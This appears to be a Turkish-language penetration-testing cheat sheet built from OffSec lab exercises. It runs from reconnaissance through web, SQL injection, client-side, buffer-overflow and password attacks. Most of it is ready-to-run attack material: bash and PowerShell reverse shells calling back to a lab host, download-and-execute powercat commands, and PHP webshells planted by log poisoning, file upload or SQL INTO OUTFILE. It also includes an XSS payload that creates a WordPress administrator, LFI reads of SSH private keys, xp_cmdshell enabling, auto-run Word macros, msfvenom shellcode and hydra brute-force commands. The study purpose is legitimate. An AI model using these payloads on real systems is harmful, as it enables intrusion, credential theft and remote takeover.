
1)INFORMATION GATHERING
A)DNS
whois megacorp.com -h 192.x.x.x
site:megacorpone.com ##google hacking##
site:megacorpone.com filetype:txt ##filetype##
##ext:php, ext:xml ve ext:py gibi aramalar sırasıyla indekslenmiş PHP Sayfalarını, XML ve Python sayfalarını bulacaktır.##
##site:megacorpone.com'u kullanabiliriz, ardından HTML sayfalarını sonuçlardan hariç tutmak için -filetype:html komutunu kullanabiliriz##
##intitle:"index of" "parent directory"##
The Google Hacking Database (GHDB) ##bak## DorkSearch6 portal
netcraft üzerinden dns sorguları yapılarak pasif bilgi toplanabilir. https://searchdns.netcraft.com ##
B)Open Source Code
Buna açık kaynaklı projeler ve GitHub,1, GitHub Gist,2 GitLab,3 ve SourceForge.4 gibi çevrimiçi kod depoları dahildir.
Daha büyük depolar için, aramanın bir kısmını otomatikleştirmeye yardımcı olacak Gitrob8 ve Gitleaks.9 gibi çeşitli araçlar kullanabiliriz
shodan.io demirci.mt , https://securityheaders.com/ , www.ssllabs.com
"DNS kayıt türleri 

    NS: Nameserver records contain the name of the authoritative servers hosting the DNS records for a domain.
    A: Also known as a host record, the "a record" contains the IPv4 address of a hostname (such as www.megacorpone.com).
    AAAA: Also known as a quad A host record, the "aaaa record" contains the IPv6 address of a hostname (such as www.megacorpone.com).
    MX: Mail Exchange records contain the names of the servers responsible for handling email for the domain. A domain can contain multiple MX records.
    PTR: Pointer Records are used in reverse lookup zones and can find the records associated with an IP address.
    CNAME: Canonical Name Records are used to create aliases for other host records.
    TXT: Text records can contain any arbitrary data and be used for various purposes, such as domain ownership verification."

for ip in $(cat list.txt); do host $ip.megacorpone.com; done oneliner dns 
for ip in $(seq 200 254); do host 51.222.169.$ip; done | grep -v "not found" not found olanları çıkararak dns bruteforce
dnsrecon ve dnsenum araçları dns için kullanılır. "dnsrecon -d megacorpone.com -t std", "dnsenum megacorpone.com"
Lolbas listesinde olmasa da Windows dns için: nslookup mail.megacorptwo.com txt kaydı için: nslookup -type=TXT info.megacorptwo.com 192.168.50.151 
C)TCP/UDP Port Scanning
netcatle tcp port tarama: nc -nvv -w 1 -z 192.168.50.152 3388-3390
netcatle udp port tarama: nc -nv -u -z -w 1 192.168.50.149 120-123
portscan trafiğini görmek için:
inbound: sudo iptables -I INPUT 1 -s 192.168.50.149 -j ACCEPT
outbound: sudo iptables -I OUTPUT 1 -d 192.168.50.149 -j ACCEPT
2 kanaldan da gelmesi için: sudo iptables -Z
nmap geldikten sonra trafiği izlemek için: sudo iptables -vn -L
nmap -oG grappable parametresidir txtye yazdırır, --top-ports=20 gibi top portlara bakılabilir. ##nmap -sT -A --top-ports=20 192.168.50.1-253 -oG top-port-sweep.txt##
nmap servislerinin ve portların kullanım sıklıklarına buradan bakılır cat /usr/share/nmap/nmap-services.
nmap -o nun tahmin edilebilir olanı iletmesi için "--osscan-guess "
nmap NSE script dosyaları /usr/share/nmap/scripts dizininde bulunur. --script-help "script" şeklinde script içeriği okunur.
Windowstan port taraması için:
Powershell üzerinde yerleşik bulunur. Test-NetConnection -Port 445 192.168.50.151
Aşağıda gösterilen PowerShell tek satırlı ile Etki Alanı Denetleyicisindeki ilk 1024 bağlantı noktasını taramak için tüm süreci daha da komutlandırabiliriz.
ps oneliner: 1..1024 | % {echo ((New-Object Net.Sockets.TcpClient).Connect("192.168.50.151", $_)) "TCP port $_ is open"} 2>$null (1den 1024 e açık portlar)
D)SMB Enum
139 yani nebios ve 445 smb çoğunlukla beraber açılırlar. NetBIOS, yerel ağdaki bilgisayarların birbirleriyle iletişim kurmasını sağlayan bağımsız bir oturum katmanı 
protokolü ve hizmetidir. SMB'nin modern uygulamaları NetBIOS olmadan çalışabilse de geriye dönük uyumluluk için TCP üzerinden NetBIOS (NBT)4 gereklidir ve bunlar 
genellikle birlikte etkinleştirilir.
netbios scan için: sudo nbtscan -r 192.168.50.0/24
windows üzerinde smb share için: net view \\dc01 /all
enum4linux smb bilgileri toplamak için kullanılabilir oldukça detaylı bilgi toplamaktadır.
E)SMTP
VRFY isteği sunucudan bir e-posta adresini doğrulamasını isterken, EXPN sunucudan bir posta listesine üye olmasını ister.
python aracıyla user dogrulama "python3 smtp.py root 192.168.50.8" connection sonrası doğrulama için "vrfy root"
netcat aracılığıyla connect olmak için: nc -nv 192.168.50.8 25
Windowstan smtp taraması: "Test-NetConnection -Port 25 192.168.50.8"
Windowstan telnetle smtp ye connection atabiliriz ve gerekli bilgileri bu şekilde alabiliriz.
Telnet yüklü değilse yüksek yetkilerle kurmak için: PS(dism /online /Enable-Feature /FeatureName:TelnetClient) yüklüyse: telnet 192.168.50.8 25
F)SNMP 
Enumeration için: sudo nmap -sU --open -p 161 192.168.50.1-254 -oG open-snmp.txt
İstersek onesixtyone aracıyla oluşturduğumuz public,private,manager gibi isimlerle bruteforce atabiliriz. "onesixtyone -c(stringler) community -i(iplerin olduğu) ips"
snmpwalkla da bilgi toplanabilir: "snmpwalk -c public -v1 -t 10 192.168.50.151"
Windows userlerini enumate etmek için: "snmpwalk -c public -v1 192.168.50.151 1.3.6.1.4.1.77.1.2.25"
snmp aracılığıyla windows processlerini incelemek için: "snmpwalk -c public -v1 192.168.50.151 1.3.6.1.2.1.25.4.2.1.2"
snmp aracılığıyla makinede yüklü yazılımların listesini çıkarmak için "snmpwalk -c public -v1 192.168.50.151 1.3.6.1.2.1.25.6.3.1.2"
snmp aracılığıyla tcp listining portları enum etmek için: snmpwalk -c public -v1 192.168.50.151 1.3.6.1.2.1.6.13.1.3
snmp üzerinde genel olarak bilgi toplamak için: snmpwalk -c public -v1 192.168.50.151 -Oa
2) VULNERABILITY MANAGEMENT
UAC, kullanıcıların yönetici ayrıcalıkları yerine standart ayrıcalıkları kullanmasına olanak tanıyan bir Windows güvenlik özelliğidir.
Yönetici kullanıcı çoğu uygulamayı ve komutu standart ayrıcalıklarla çalıştırır ve yalnızca gerektiğinde yönetici ayrıcalıklarını alır. UAC doğası gereği taramamıza da müdahale edebilir.
A)NSE script grep: kali@kali:/usr/share/nmap/scripts$ cat script.db  | grep "\"vuln\""
nmap full vulnerability taraması için : sudo nmap -sV -p 443 --script "vuln" 192.168.50.124
nmap script db update: --script-updatedb
nmap özellikle script belirtmek için sudo nmap -sV -p 443 --script "http-vuln-cve2021-41773" 192.168.50.124
curl kullanımı örnek bir pat traversal zafiyeti: curl http://192.168.242.13:443/cgi-bin/.%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd "çıktısı passwd yazdırmak"
3)WEB APPLICATION (meteor dizini unutma)
önce keşif: sudo nmap -p80  -sV 192.168.50.20, enum devamı için: sudo nmap -p80 --script=http-enum 192.168.50.20
application teknolojisi keşfi için wappalyzer.com kullanılabilir.
JavaScript kitaplıklarının bazı sürümlerinin çeşitli güvenlik açıklarından etkilendiği bilindiğinden bu değerli veriler olabilir.
directory fuzz için: gobuster dir -u 192.168.50.20 -w /usr/share/wordlists/dirb/common.txt -t 5
intercept proxy araya girerek trafiği durdurur, intruder: davetsiz misafir atakların olduğu kısım. repeater istekleri tekrarlamaya yarar.
burp bruteforce için post isteğini logine giderken yakala intrudere gönder password kısmını add olarak ekle payload ayarla ve start attack.
web enumda inspector ve source code yapmayı unutma
web sayfalarındaki robots.txt izin verilenler ve engellenen sayfaları yazar. sitemap sayfaları önemli.
api application programming interfaces sorgularken genelde gelen dönüş şekli: /api_name/v1
api bruteforce pattern için: {GOBUSTER}/v1, {GOBUSTER}/v2 ## buradaki gobuster sadece placeholder worlistten dener önemli.
api bruteforcei için: gobuster dir -u http://192.168.50.16:5002 -w /usr/share/wordlists/dirb/big.txt -p pattern
api ucu bulduktan sonra pathe curl atarak api bilgilerini çekebiliriz.
curlden gelen api kullanıcı bilgilerinden sonra admini ekleyerek bruteforce gobuster dir -u http://192.168.50.16:5002/users/v1/admin/ -w /usr/share/wordlists/dirb/small.txt
curl defaultta get isteği kullanır bazı yerlerde get methodu yasaklı olabilir ve post veya put gibi parametreler denenebilir.
curlle isteği credentiallerle json olarak göndermek: curl -d '{"password":"fake","username":"admin"}' -H 'Content-Type: application/json'  http://192.168.50.16:5002/users/v1/login
sonuç gelmediği için register olmayı deneyeceğiz: curl -d '{"password":"lab","username":"offsecadmin"}' -H 'Content-Type: application/json'  http://192.168.50.16:5002/users/v1/register
admin true değerini vererek ve mail adresi ekleyerek api login: curl -d '{"password":"lab","username":"offsec","email":"pwn@offsec.com","admin":"True"}' -H 'Content-Type: application/json' http://192.168.50.16:5002/users/v1/register
sonrasında login: curl -d '{"password":"lab","username":"offsec"}' -H 'Content-Type: application/json'  http://192.168.50.16:5002/users/v1/login
login sonrası jwt token döndü. bu tokenle şifre değiştirmeyi deneyeceğiz.
jwt tokeniyle post methoduyla pass change için: curl  \
  'http://192.168.50.16:5002/users/v1/admin/password' \
  -H 'Content-Type: application/json' \
  -H 'Authorization: OAuth eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJleHAiOjE2NDkyNzEyMDEsImlhdCI6MTY0OTI3MDkwMSwic3ViIjoib2Zmc2VjIn0.MYbSaiBkYpUGOTH-tw6ltzW0jNABCDACR3_FdYLRkew' \
  -d '{"password": "pwned"}'
jwt tokeniyle put kullanalarak pass change için: curl -X 'PUT' \
  'http://192.168.50.16:5002/users/v1/admin/password' \
  -H 'Content-Type: application/json' \
  -H 'Authorization: OAuth eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJleHAiOjE2NDkyNzE3OTQsImlhdCI6MTY0OTI3MTQ5NCwic3ViIjoib2Zmc2VjIn0.OeZH1rEcrZ5F0QqLb8IHbJI7f9KaRAkrywoaRUAsgA4' \
  -d '{"password": "pwned"}'
sitemap.xml ve robots.txt ye bakmayı unutma. http headerlere bakmayı unutma ve base64 decode unutma. online compiler ve decoderleri kullan. javascript vs için.
ctrl+shift+K dan tarayıcının konsolunu açarak javascript komutlarını derlemek faydalı olacaktır.
html inject ve xss için kullanılan en yaygın karakterler:" < > ' " { } ; "
xss için user-agent değeri manipüle edilebilir: <script>alert(tolga)</script>
csrf sosyal mühendislik gibi birine link gönderilerek yapılan bir atak türüdür. sayfanın html koduna gömülüp bağlantı olarak gösterilir.

csrf için: <a href="http://fakecryptobank.com/send_btc?account=ATTACKER&amount=100000"">Check out these awesome cat memes!</a>

wordpress nonce için: var ajaxRequest = new XMLHttpRequest();
var requestURL = "/wp-admin/user-new.php";
var nonceRegex = /ser" value="([^"]*?)"/g;
ajaxRequest.open("GET", requestURL, false);
ajaxRequest.send();
var nonceMatch = nonceRegex.exec(ajaxRequest.responseText);
var nonce = nonceMatch[1];

wordpress yeni admin hesabı oluşturmak: var params = "action=createuser&_wpnonce_create-user="+nonce+"&user_login=attacker&email=attacker@offsec.com&pass1=attackerpass&pass2=attackerpass&role=administrator";
ajaxRequest = new XMLHttpRequest();
ajaxRequest.open("POST", requestURL, true);
ajaxRequest.setRequestHeader("Content-Type", "application/x-www-form-urlencoded");
ajaxRequest.send(params);

javascript kodunu küçültmek için jscompresser kullanılabilir.

javascript encoding javascript fonksiyonu:function encode_to_javascript(string) {
            var input = string
            var output = '';
            for(pos = 0; pos < input.length; pos++) {
                output += input.charCodeAt(pos);
                if(pos != (input.length - 1)) {
                    output += ",";
                }
            }
            return output;
        }
        
let encoded = encode_to_javascript('insert_minified_javascript')
console.log(encoded)

js encoding js fonksiyonunun devamı: encode_to_javascript işlevi, küçültülmüş JS dizesi parametresini ayrıştıracak ve charCodeAt9 yöntemini kullanarak her karakteri karşılık gelen UTF-16 tamsayı koduna dönüştürecektir.

Fonksiyonu tarayıcının konsolundan çalıştıralım.

bu methodlar encode için kullanılabilir: fromCharCode10 yöntemiyle çözerek, ardından eval()11 yöntemiyle çalıştırarak çalıştıracağız. (base64 methodu da denenebilir) 


X-FORWARDED-FOR http header xss için faydalı olabilir.

wordpress plugin rev shell unutma sınavda gelebilir/revshell desktopta plugin ismiyle

DIRECTORY TRAVERSAL

../../../ kök dizine ulaşana kadar anlamlıdır. kök dizine ulaştıysa sayısının bir önemi yoktur, fazla tabiliriz.

Linux sistemlerinde /var/www/html/ dizini genellikle web kökü olarak kullanılır.

Sayfalardaki linklere ve butonlara gelerek sayfa hakkında bilgi toplamalıyızz php, diin adı gibi bilgilere bakmalıyız.

LFI için bu dizin faydalı olabilir unutma: http://mountaindesserts.com/meteor/index.php?page=../../../../../../../../../home/offsec/.ssh/id_rsa 

curlle çekmek için: curl http://mountaindesserts.com/meteor/index.php?page=../../../../../../../../../home/offsec/.ssh/id_rsa

ssh key için izin kullanıcı ve sahibin sadece okuyacağı şekilde verilmeli yoksa çok fazla izin olduğu için hata verecektir. komut: chmod 400 ssh_key

ssh login için komut: ssh -i dt_key -p 2222 offsec@mountaindesserts.com

Windows'ta, tüm yerel kullanıcılar tarafından okunabilen dizin geçişi güvenlik açıklarını test etmek için C:\Windows\System32\drivers\etc\hosts dosyasını kullanabiliriz.

Microsoft belgelerini incelediğimizde6 günlüklerin C:\inetpub\logs\LogFiles\W3SVC1\ konumunda bulunduğunu öğreniyoruz.

Hedef bir IIS web sunucusu çalıştırırken her zaman kontrol etmemiz gereken başka bir dosya da şifreler veya kullanıcı adları gibi hassas bilgiler içerebilen C:\inetpub\wwwroot\web.config dosyasıdır.

windowsta lfi denerken hem eğik hem ters çizgiyi kullanmalıyız. "/ veya \" bazen değişebilir.

grafana 8x path traversal için: curl --path-as-is http://192.168.191.193:3000/public/plugins/alertlist/../../../../../../../../../../../../../../../../Users/install.txt //  (C parametresini koyma) zafiyetli path 

apache 2.4.49 da cgi-bin dizini directory traversal. Directory traversal için char encoding: curl http://192.168.50.16/cgi-bin/%2e%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd

path traversal için burpteki "url-encode all characters" methoduyla "../" kısımları encode edilebilir. Asıl dizin sonundaki ve okunacak dizinin başındaki "/" olduğu gibi kalmalı.


LFI

apache log poisoning zafiyeti için:  /var/log/apache2/Access.log dosyasına yazılır.

user-agent parametresine cmd çağırabilmek için gömülen kod: <?php echo system($_GET['cmd']); ?>

directory traversal sadece dosyayı okutturur. lfi ise kod çalıştırmaya, dosya çalıştırmaya yarar.

oneliner reverseshell: bash -i >& /dev/tcp/192.168.119.3/4444 0>&1

komut yazarken "boşluk" yerine "%20" koy. örnek: ../../../../../../var/log/apache2/access.log&cmd=ls%20-la

LFI içerisinde reverseshell gömebilir veya ssh keyimizi karşı tarafa yazdırabiliriz.

php için Bashle rev shell çağırmak için: bash -c "bash -i >& /dev/tcp/192.168.119.3/4444 0>&1"

özel karakterlerin encode edilmiş hali: bash%20-c%20%22bash%20-i%20%3E%26%20%2Fdev%2Ftcp%2F192.168.119.3%2F4444%200%3E%261%22 

rev shell için get kısmında gönderilen isteğin all encode edilmiş hali: GET /meteor/index.php?page=../../../../../../../../../var/log/apache2/access.log&cmd=%62%61%73%68%20%2d%63%20%22%62%61%73%68%20%2d%69%20%3e%26%20%2f%64%65%76%2f%74%63%70%2f%31%39%32%2e%31%36%38%2e%34%35%2e%32%30%34%2f%33%32%33%32%20%30%3e%26%31%22 HTTP/1.1

windowsta php aracılığıyla log poisoning için: Apache günlükleri C:\xampp\Apache\logs\ konumunda bulunabilir.

PHP WRAPPER

wrapper için filter: curl http://mountaindesserts.com/meteor/index.php?page=php://filter/resource=admin.php

admin.phpdeki base64 encode edilmiş kodları da gösterir: curl http://mountaindesserts.com/meteor/index.php?page=php://filter/convert.base64-encode/resource=admin.php

encode edilmiş kodu decode etmek için: echo "PCFET0NUWVBFIGh0bWw+CjxodG1sIGxhbmc9ImVuIj4KPGhlYWQ+CiAgICA8bWV0YSBjaGFyc2V"| base64 -d

"data://" wrapper kod çalıştırmak için kullanılabilir.

data wrapper, veri öğelerini çalışan web uygulamasının koduna düz metin veya base64 kodlu veriler olarak gömmek için kullanılır. Bu, yerel bir dosyayı PHP koduyla zehirleyemediğimizde alternatif bir yöntem sunar.

data wrapperle komut çalıştırmak için: curl "http://mountaindesserts.com/meteor/index.php?page=data://text/plain,<?php%20echo%20system('ls');?>"

php cmd komutunu base64e çevirmek için: echo -n '<?php echo system($_GET["cmd"]);?>' | base64

sonrasında base64 haliyle göndermek için: curl "http://mountaindesserts.com/meteor/index.php?page=data://text/plain;base64,PD9waHAgZWNobyBzeXN0ZW0oJF9HRVRbImNtZCJdKTs/Pg==&cmd=ls"

RFI

Kali Linux, /usr/share/webshells/php/ dizininde RFI için kullanılabilecek çeşitli PHP web kabukları içerir. Bu dizindeki simple-backdoor.php kullanılabilir.

Usage: http://target.com/simple-backdoor.php?cmd=cat+/etc/passwd

http server: python3 -m http.server 80

curlle rfi: curl "http://mountaindesserts.com/meteor/index.php?page=http://192.168.119.3/simple-backdoor.php&cmd=ls"

/home/"username"/.ssh/"authorized_keys" dosyasını kontrol etmeyi unutma

FILE UPLOAD

Örneğin, web uygulaması Dizin Geçişine karşı savunmasızsa, dosya yükleme isteğinde göreceli bir yol kullanabilir ve yetkili_anahtarlar gibi dosyaların üzerine yazmayı deneyebiliriz. Ayrıca dosya yükleme mekanizmalarını XML Harici Varlık (XXE)1 veya Siteler Arası Komut Dosyası Çalıştırma (XSS)2 saldırılarıyla da birleştirebiliriz. Örneğin, SVG3 dosya türüne sahip bir profile avatar yüklememize izin verildiğinde, dosya içeriğini görüntülemek ve hatta kod yürütmek için bir XXE saldırısı yerleştirebiliriz.

Bu filtreyi atlamanın bir yöntemi, dosya uzantısını .phps veya .php7 gibi daha az kullanılan bir PHP dosya uzantısı2 ile değiştirmektir. Bu, yalnızca en yaygın dosya uzantıları olan .php ve .phtml'yi kontrol eden basit filtreleri atlamamıza olanak tanıyabilir. Bu alternatif dosya uzantıları çoğunlukla PHP'nin eski sürümleri veya belirli kullanım durumları için kullanılıyordu, ancak modern PHP sürümleriyle uyumluluk açısından hala destekleniyorlar.

Filtreyi atlamamızın bir başka yolu da dosya uzantısındaki karakterleri büyük harfe çevirmektir. Kara liste, yüklenen dosyanın dosya uzantısını yalnızca küçük harfli PHP dosya uzantılarını içeren bir dize listesiyle karşılaştırarak uygulanabilir. Eğer öyleyse, filtreyi atlamak için yüklenen dosya uzantısını büyük harf karakterlerle güncelleyebiliriz.

Simple-backdoor.php dosya uzantımızı .php'den .pHP'ye güncelleyerek ikinci yöntemi deneyelim. Dosyayı terminalde veya dosya gezgininde yeniden adlandırdıktan sonra web formu aracılığıyla yükleyeceğiz.

windowsta büyük harfle file upload bypass ve simple backdoor.php upload: curl http://192.168.50.189/meteor/uploads/simple-backdoor.pHP?cmd=dir

kalide oneliner powershell reverseshell oluşturmak için: pwsh

$Text = '$client = New-Object System.Net.Sockets.TCPClient("192.168.119.3",4444);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + "PS " + (pwd).Path + "> ";$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()'

$Bytes = [System.Text.Encoding]::Unicode.GetBytes($Text)  ##text/string olarak kaydedilmesi ve encode etmek için.

$EncodedText =[Convert]::ToBase64String($Bytes)

$EncodedText

çıktı: JABjAGwAaQBlAG4AdAAgAD0AIABOAGUAdwAtAE8AYgBqAGUAYwB0ACAAUwB5AHMAdABlAG0ALgBOAGUAdAAuAFMAbwBjAGsAZQB0
...
AYgB5AHQAZQAuAEwAZQBuAGcAdABoACkAOwAkAHMAdAByAGUAYQBtAC4ARgBsAHUAcwBoACgAKQB9ADsAJABjAGwAaQBlAG4AdAAuAEMAbABvAHMAZQAoACkA

komutu hedef makinede basic php backdoorla çalıştırmak için: curl http://192.168.50.189/meteor/uploads/simple-backdoor.pHP?cmd=powershell%20-enc%20JABjAGwAaQBlAG4AdAAgAD0AIABOAGUAdwAtAE8AYgBqAGUAYwB0ACAAUwB5AHMAdABlAG0ALgBOAGUAdAAuAFMAbwBjAGsAZQB0

kali all webshells: ls -la /usr/share/webshells

bu dizin kontrol: C:\xampp\passwords.txt

ssh key oluşturmak için: ssh-keygen  // cat fileup.pub > authorized_keys

ssh bağlantılarında önceki hostlardan dolayı sorun olmaması için: rm ~/.ssh/known_hosts

örnek ssh connection: ssh -p 2222 -i fileup root@mountaindesserts.com

COMMAND INJECTION

textboxta repo klonlamak için: git clone https://github.........

burpte bu isteğin "archive" parametresinde gittiğini görüyoruz ve buraya ipconfig gibi komutlar deneyebiliriz.

aynı isteği curlle göndermek için: curl -X POST --data 'Archive=ipconfig' http://192.168.50.189:8000/archive  ama bu istek wafa takıldı.

burada sadece git komutunun izin verildiğini gördük. windosta git version sorgusu yapılınca windows olduğunu belli eder ama linux sadece version verir.

url encoded semicolon: %3B (yani ;) // && parametresiyle de 2 farklı komutu çalıştırabiliriz.

curlle encoded istek: curl -X POST --data 'Archive=git%3Bipconfig' http://192.168.50.189:8000/archive

windowsta komutun cmd de mi yoksa powershellde mi çalıştığını göstermek için: (dir 2>&1 *`|echo CMD);&<# rem #>echo PowerShell

powercatle shell almak için: Powercat, Kali'de bulunan Netcat'in PowerShell uygulamasıdır. Yeni bir terminal başlatalım, Powercat'i kali kullanıcısının ana dizinine kopyalayalım ve aynı dizinde bir Python3 web sunucusu başlatalım.

komutu: cp /usr/share/powershell-empire/empire/server/data/module_source/management/powercat.ps1 .

powershellde oluşturduğumu http serverden powercat.ps1 i çekmek ve çalıştırmak için: IEX (New-Object System.Net.Webclient).DownloadString("http://192.168.119.3/powercat.ps1");powercat -c 192.168.119.3 -p 4444 -e powershell 

powershell ps1 leri için bu dizine bak: /usr/share/powershell-empire/empire/server/data/module_source/

shell almak için için netcatin bütün revshellerini dene linux üzerinde.

$(ls+-la) kaçış için.

command injection methodları için: https://book.hacktricks.xyz/pentesting-web/command-injection

sınavda aspx için gelebilir: http://192.168.242.192/cmdasp.aspx?cmd=dir //webshellİ+base64 encoding to powershell + reverse

os injection için read vs olmazsa sleeple dene: (sleep+5)

SQL INJECTION

sql komutu: SELECT * FROM users WHERE user_name='leon'

koynak koduna gömülmüş sql sorgusu: <?php
$uname = $_POST['uname'];
$passwd =$_POST['password'];

$sql_query = "SELECT * FROM users WHERE user_name= '$uname' AND password='$passwd'";
$result = mysqli_query($con, $sql_query);
?>

anlatımı: Bunun yerine kullanıcı "leon '+!@#$" girerse, SQL sunucusu SELECT * FROM kullanıcılar WHERE kullanıcı_adı= leon'+!@#$ sorgusunu çalıştıracaktır. Kod bloğumuzdaki hiçbir şey bu özel karakterleri kontrol etmez ve güvenlik açığına neden olan da bu filtreleme eksikliğidir.

mysql connection: mysql -u root -p'root' -h 192.168.50.16 -P 3306 // version için: select version();

sessiondaki useri bulmak için: select system_user();

sistemdeki varolan dbleri görmek için: show databases;

kullanıcının encrypted passwordunu çekmek için: SELECT user, authentication_string FROM mysql.user WHERE user = 'offsec';

impacketle mssql connection: impacket-mssqlclient Administrator:Lab123@192.168.50.18 -windows-auth

mssql version öğrenme komutu: SELECT @@version;

mssql db isimlerini çekmek için: SELECT name FROM sys.databases;

SELECT * FROM offsec.information_schema.tables; offsec içerisindeki bilgileri çekmek için

user tablosundaki user ve pass bilgilerini çekmek için: select * from offsec.dbo.users;

user şifre doğrulaması için kullanılan plugin sorgusu: SELECT plugin, authentication_string FROM mysql.user WHERE user = 'offsec';

mssql sysusers altındaki tum sütünları dökmek için: SELECT * FROM sysusers;

mysql önce show databases; sonra use database; sonra select * from users; de ve users altındaki tüm bilgileri dök.

sql injection authenticating bypass test: offsec' OR 1=1 -- //

inject edilmiş hali: SELECT * FROM users WHERE user_name= 'offsec' OR 1=1 --

username kısmında "offsec'" yaptıktan sonra hata gelirse sql inject var.

error tabanlı sql inject için komut: ' or 1=1 in (select @@version) -- //

mysql error tabanlı sql inject user çekmek için: ' OR 1=1 in (SELECT * FROM users) -- //

yukarıdaki payload hepsini çekmeye çalıştığı için hata verdi sadece password çekmek için: ' or 1=1 in (SELECT password FROM users) -- //

sadece şifreler geldiğinde kime ait belli olmadığı için sadece admini dahil ederek sorgu: ' or 1=1 in (SELECT password FROM users WHERE username = 'admin') -- //

union based sql: UNION anahtar sözcüğü, fazladan bir SELECT ifadesinin yürütülmesine olanak tanıdığı ve sonuçları aynı sorguda sağladığı ve böylece iki sorguyu tek bir ifadede birleştirdiği için kötüye kullanıma yardımcı olur.

search kısmı da sql inject için kullanılabilir.

sütunların tam sayısını doğrulamak için: ' ORDER BY 1-- //

sql union injectionla enumeration: %' UNION SELECT database(), user(), @@version, null, null -- //

sorguyu en sağa kaydırdık: ' UNION SELECT null, null, database(), user(), @@version  -- //

Mevcut Veritabanı Tablolarını ve Sütunlarını Alma: ' union select null, table_name, column_name, table_schema, null from information_schema.columns where table_schema=database() -- //

database için bir enum daha: ' UNION SELECT null, username, password, description, null FROM users -- //

boolean tabanlı sql injection test etmek için url payload: http://192.168.50.16/blindsqli.php?user=offsec' AND 1=1 -- //

time based sqli payload: http://192.168.50.16/blindsqli.php?user=offsec' AND IF (1=1, sleep(3),'false') -- //

mssql xp_cmdshell activate: impacket-mssqlclient Administrator:Lab123@192.168.50.18 -windows-auth
EXECUTE sp_configure 'show advanced options', 1;
RECONFIGURE;
EXECUTE sp_configure 'xp_cmdshell', 1;
RECONFIGURE;

xp_cmdshell komut çalıştırmak için: EXECUTE xp_cmdshell 'whoami';

mssqlden into fileye webshell yazdırmak için: ' UNION SELECT "<?php system($_GET['cmd']);?>", null, null, null, null INTO OUTFILE "/var/www/html/tmp/webshell.php" -- //

sqlmap komutu: sqlmap -u http://192.168.50.19/blindsqli.php?user=1 -p user

dump etmek için: sqlmap -u http://192.168.50.19/blindsqli.php?user=1 -p user --dump

önce post isteği txt olarak alınaack ve sqlmap shell için: sqlmap -r post.txt -p item  --os-shell  --web-root "/var/www/html/tmp" ## yazılabilir dizin adıyla beraber.

CLIENT SIDE ATTACKS	

dosya metadata incelemek için: exiftool -a -u brochure.pdf

canarytokens.org fingerprint toplamak için kullanılır.

powershell çağıran makro: Sub MyMacro()

  CreateObject("Wscript.Shell").Run "powershell"
  
End Sub

word dosyası çalıştıktan sonra otomatik pwshell çağıran makro: Sub AutoOpen()

  MyMacro
  
End Sub

Sub Document_Open()

  MyMacro
  
End Sub

Sub MyMacro()

  CreateObject("Wscript.Shell").Run "powershell"
  
End Sub

base 64 encoded reverse shell kodunu bölen python scripti: str = "powershell.exe -nop -w hidden -e SQBFAFgAKABOAGUAdwA..."

n = 50

for i in range(0, len(str), n):
	print("Str = Str + " + '"' + str[i:i+n] + '"')

powershelle powercati çekip çalıştıran komut: IEX(New-Object System.Net.WebClient).DownloadString('http://192.168.119.2/powercat.ps1');powercat -c 192.168.119.2 -p 4444 -e powershell

LOCATING PUBLIC EXPLOITS

Exploit DB ve packet storm güncel zafiyetler için bakılır.

google exploit search: firefox --search "Microsoft Edge site:exploit-db.com"

searchsploit search: searchsploit remote smb microsoft windows

exploit kopyalamak için: searchsploit -m windows/remote/48537.py

nmapte exploit aramak için: grep Exploits /usr/share/nmap/scripts/*.nse

nmapte script hakkında yardım almak için: --script-help

web sitelerindeki uygulamaların versiyonlarına bakmayı unutma

netcat var mı yok mu phpshellden sorgulamak için: curl http://192.168.50.11/project/uploads/users/420919-backdoor.php --data-urlencode "cmd=which nc"

php shellden netcat shelle geçmek için: curl http://192.168.50.11/project/uploads/users/420919-backdoor.php --data-urlencode "cmd=nc -nv 192.168.50.129 6666 -e /bin/bash"

linux dizin bulmak için: find / -type d -name 'httpdocs'

port 1978 wifi mouse rce exploit: exploit/windows/misc/wifi_mouse_rce

BOF

c bof komutu: *buffer[64]*
...
strcpy(buffer, argv[1]);

cross compiler install: sudo apt install mingw-w64

compile etmek için: i686-w64-mingw32-gcc 42341.c -o syncbreeze_exploit.exe -lws2_32

msfvenom çıktısı için: msfvenom -p windows/shell_reverse_tcp LHOST=192.168.50.4 LPORT=443 EXITFUNC=thread -f c –e x86/shikata_ga_nai -b "\x00\x0a\x0d\x25\x26\x2b\x3d"

compile etmek için: i686-w64-mingw32-gcc 42341.c -o syncbreeze_exploit.exe -lws2_32

AV EVASION

AV bileşenleri:  Dosya Motoru
     Bellek Motoru
     Ağ Motoru
     Parçalayıcı
     Emülatör/Korumalı Alan
     Tarayıcı Eklentisi
     Makine Öğrenimi Motoru

AV algılama teknikleri:  Signature-based Detection
    Heuristic-based Detection
    Behavioral Detection
    Machine Learning Detection


PASSWORD ATTACKS

Leak olmuş şifreler için bak: ScatteredSecrets4

username list: /usr/share/wordlists/dirb/others/names.txt

hydra -l admin -P /usr/share/wordlists/rockyou.txt 192.168.170.141 -s 81 http-post-form '/admin/login.php:username=admin&password=^PASS^&login=:Incorrect password'

hydra ssh brute: hydra -l george -P /usr/share/wordlists/rockyou.txt -s 2222 ssh://192.168.50.201

hydra rdp brute: hydra -L /usr/share/wordlists/dirb/others/names.txt -p "SuperS3cure1337#" rdp://192.168.50.202

hydra ftp brute: hydra -l itadmin -P /usr/share/wordlists/rockyou.txt ftp://192.168.236.202

hashcat benchmark: hashcat -b

passwordlist oluşturmak için: head /usr/share/wordlists/rockyou.txt > demo.txt

sed -i '/^1/d' demo.txt ## 1 le başlayanları kaldırmak için

cat demo.txt

